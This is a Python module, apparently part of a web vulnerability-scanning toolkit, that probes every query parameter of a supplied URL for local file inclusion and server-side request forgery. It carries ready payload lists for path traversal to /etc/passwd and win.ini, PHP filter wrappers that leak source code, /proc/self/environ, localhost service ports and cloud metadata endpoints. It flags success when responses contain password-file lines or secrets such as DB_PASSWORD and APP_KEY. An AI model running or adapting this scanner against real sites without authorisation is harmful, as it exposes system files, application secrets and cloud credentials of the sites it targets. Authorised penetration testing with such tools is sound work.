#!/usr/bin/env python3
# modules/scanner/ssrf_lfi.py - SSRF & LFI checker

from urllib.parse import urlparse, parse_qs, urlencode, urlunparse
from utils.color import green, red, yellow, cyan
from utils.http import get

LFI_PAYLOADS = [
    "../../../../../../../../etc/passwd",
    "....//....//....//....//....//....//etc/passwd",
    "/etc/passwd",
    "php://filter/convert.base64-encode/resource=index.php",
    "php://filter/read=string.rot13/resource=index.php",
    "file:///etc/passwd",
    "....\/....\/....\/....\/....\/....\/etc/passwd",
    "/proc/self/environ",
    "C:\\Windows\\win.ini",
    "..\\..\\..\\..\\..\\..\\..\\Windows\\win.ini",
]

SSRF_PAYLOADS = [
    "http://127.0.0.1",
    "http://localhost",
    "http://127.0.0.1:80",
    "http://127.0.0.1:22",
    "http://127.0.0.1:3306",
    "http://169.254.169.254/latest/meta-data/",
    "http://metadata.google.internal/computeMetadata/v1/",
    "http://[::1]",
    "http://0.0.0.0",
    "http://2130706433",  # 127.0.0.1 decimal
]

LFI_SIGS = ["root:x:", "root:!:", "[extensions]", "for 16-bit app support", "DB_PASSWORD", "APP_KEY"]

def inject(url, param, payload):
    parsed = urlparse(url)
    qs = parse_qs(parsed.query)
    qs[param] = [payload]
    new_query = urlencode(qs, doseq=True)
    return urlunparse((parsed.scheme, parsed.netloc, parsed.path, parsed.params, new_query, parsed.fragment))

def run(url):
    print(cyan(f"\n[+] SSRF / LFI scanner → {url}"))
    parsed = urlparse(url)
    qs = parse_qs(parsed.query)
    if not qs:
        print(yellow("[*] No params. Provide ?file= or ?url= style URL"))
        return []

    results = []
    for param in qs:
        print(yellow(f"[*] Testing param: {param}"))

        # LFI
        for p in LFI_PAYLOADS:
            test = inject(url, param, p)
            r = get(test, timeout=8)
            if r is None:
                continue
            body = r.text
            for sig in LFI_SIGS:
                if sig in body:
                    print(green(f"[+] LFI → {param} = {p}"))
                    results.append({"type": "lfi", "param": param, "payload": p, "url": test})
                    break

        # SSRF (basic)
        for p in SSRF_PAYLOADS:
            test = inject(url, param, p)
            r = get(test, timeout=6)
            if r is None:
                continue
            # very basic: if response changes a lot or contains internal indicators
            if "meta-data" in r.text.lower() or "ami-id" in r.text.lower() or "root:x:" in r.text:
                print(green(f"[+] SSRF → {param} = {p}"))
                results.append({"type": "ssrf", "param": param, "payload": p, "url": test})

    if not results:
        print(red("[-] No LFI/SSRF found with current payloads"))
    else:
        print(yellow(f"\n[*] Found {len(results)} issues"))
    return results

if __name__ == "__main__":
    import sys
    if len(sys.argv) < 2:
        print("Usage: python ssrf_lfi.py <url_with_params>")
        sys.exit(1)
    run(sys.argv[1])
